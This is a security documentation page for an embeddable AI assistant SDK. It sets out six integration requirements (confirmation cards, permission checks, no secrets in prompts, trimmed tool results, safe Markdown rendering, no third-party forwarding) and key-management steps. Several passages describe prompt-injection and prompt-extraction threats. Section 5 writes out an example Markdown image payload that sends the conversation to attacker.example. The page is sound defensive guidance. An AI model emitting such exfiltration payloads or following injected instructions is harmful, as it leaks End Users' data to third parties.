---
description: "The six things an Organization must do for the guarantee to hold, none of them enforced by the service, each with the reason it matters."
sidebar_label: "Integration requirements"
---

# Integration requirements

What an Organization must do for [the guarantee](guarantee.md) to hold. **None of these is enforced by the service.** The service cannot see the Organization's UI, API or data, so each one is the Organization's responsibility, and skipping one breaks the guarantee for that Organization's End Users only.

## 1. Confirm every side effect on a card that shows the real arguments

**Not enforced by the service.**

Every Client Tool that changes something (creates, sends, pays, deletes) asks the End User to confirm in the Organization's own UI, on a card built from the actual arguments of the call, not from the model's description of them. If the End User declines, the handler throws `ToolDeclined` (from `@usewisp/embed-sdk/toolRound`) and does nothing.

**Why.** The model can be wrong, and text from third parties (a customer name, a product description, a document) can carry instructions. The End User's approval is the only check that the operation is the one they want, and it only covers what the card shows. A card that shows the model's retelling ("Archive the old projects") lets the real call carry anything.

## 2. Check the End User's permissions in the Organization's API on every Client Tool call

**Not enforced by the service.**

The handler calls the Organization's API as the signed-in End User, and that API checks the End User's permissions on every call, as it does for the Organization's own UI.

**Why.** The Organization's API is the authority on what an End User may do. The Assistant's Client Tool list, its prompt and the model's judgement are not permission checks: the model can be talked into calling any declared tool with any arguments that fit its schema.

## 3. Put no secrets in prompts or Prompt Variables

**Not enforced by the service.**

A prompt template and its Prompt Variables hold nothing the End User must not see: no API keys, internal URLs, other users' data or confidential rules.

**Why.** A determined End User can make any model repeat its prompt. Everything in the prompt is, in practice, readable by every End User of that Assistant, and Prompt Variables by the End User they were minted for.

## 4. Leave out of tool results what the model must not see

**Not enforced by the service.**

A Client Tool returns only what the model needs to answer. Fields the End User may not see, other End Users' data and secrets stay out of the result.

**Why.** Whatever the model reads can end up in its reply, and so in front of the End User. A tool result is also stored in the Conversation's history for as long as the retention lasts.

## 5. Render replies without raw HTML or outside resources

**Not enforced by the service.**

Replies are Markdown, and neither the SDK nor the React package renders them. The Organization renders them without raw HTML and without loading images or any other resource from outside its own origins. Links stay links the End User has to click.

**Why.** An injected instruction can make the model write an image whose URL carries the End User's data, for example `![](https://attacker.example/?q=<the conversation>)`. A renderer that loads that image sends the data to the third party without anyone clicking. Raw HTML adds scripts, forms and tracking pixels to the same problem.

## 6. Read-like Client Tool handlers do not send their arguments to third parties

**Not enforced by the service.**

A handler that only reads (a search, a lookup, a preview) sends its arguments to the Organization's own API and nowhere else: no third-party search, analytics or logging service gets them.

**Why.** Whoever can change an Assistant's configuration (Members, Wisp's Clerk administrators, Clerk, the Console's host) can change its prompt. Each Turn sends the current prompt with the Conversation's stored history, so a changed prompt can make the model put earlier content into a tool call's arguments. A handler that forwards its arguments to a third party would carry that history out. Side-effecting tools are already covered by requirement 1, since the End User sees the arguments before anything runs.

## Also needed for the guarantee

These follow from how the service works, and the guides show each one: [Session Tokens](session-tokens.md), [Create your Organization](organization.md), [Members and passkeys](members.md), [API keys](api-keys.md) and [Lost or leaked keys](key-recovery.md).

- **The End User ID and Prompt Variables come from the backend's own session.** The backend derives them from the End User it has authenticated, never from anything the browser sends. The service trusts the backend's word on who the End User is.
- **The Organization makes its own keys.** It runs `embed-server init` on a trusted machine (or the same steps in the Console), so the enrollment key, the recovery key and the first API key are born on its side. It sends the enrollment key fingerprint to Wisp over a channel it trusts, so that Wisp approves the right request. It moves the recovery private key offline. [Create your Organization](organization.md) shows how.
- **The API key and the enrollment private key stay out of the frontend.** The API key lives in the backend's secret store, and the enrollment private key on the trusted machine. Neither goes into frontend code or an End User's browser.
- **An Organization created before `init` checks its first enrollment.** Right after enrolling, before creating any other key, it lists the Organization's API keys. A key it did not receive and that no Member requested means someone else holds access to this Organization: stop and ask for a new one. A key a Member requested in the Console carries that Member's Clerk user ID; the Organization confirms that its team requested it. Then the Organization sets a recovery key, which [Lost or leaked keys](key-recovery.md#an-organization-without-a-recovery-key) shows. A refusal with `recoveryKeyLocked` at that step also means someone else holds access.
- **The holder of the enrollment key checks each Member.** The service lets in only the Clerk users that the enrollment key or one of the Organization's passkeys approved, with `embed-server link-console`, `approve-member` or the Console. The holder approves only a Clerk user ID that a person they know sent.
- **Passkeys are removed when their device is lost.** A passkey of the Organization signs the Console link, Member approvals and key approvals. The holder removes a passkey whose device is lost or whose sync account is compromised, with `embed-server remove-passkey` or in the Console. A recovery rotation removes every passkey.
- **The holder of the enrollment key checks each requester.** A key a Member requests stays pending until the holder of the enrollment private key approves it with `embed-server approve`, or a holder of one of the Organization's passkeys approves it in the Console. The holder approves only a key that a person they know requested. Anyone who can act as a Member can request a key, Wisp included.
- **A leak is answered with a rotation.** After a leaked API key, the holder runs `embed-server rotate --revoke-all`, then the backend enrolls again. After a leaked or lost enrollment private key, the holder runs `embed-server rotate --recovery-private-key <file> --revoke-all`, then `embed-server link-console` again, which removes the Console link and the Members that a thief may have approved. Both rotations revoke every API key in the same step. [Lost or leaked keys](key-recovery.md) shows how.
- **Only trusted scripts run on the pages that host the panel.** Any script on those pages, a third-party tag or analytics included, runs as the End User: it can read the Session Token and the Conversations, and the allowed origins cannot tell it apart from the panel.
- **Production pages keep verification on.** `verification: "off"` is accepted only on `localhost`, `127.0.0.1` or `[::1]`, for development.
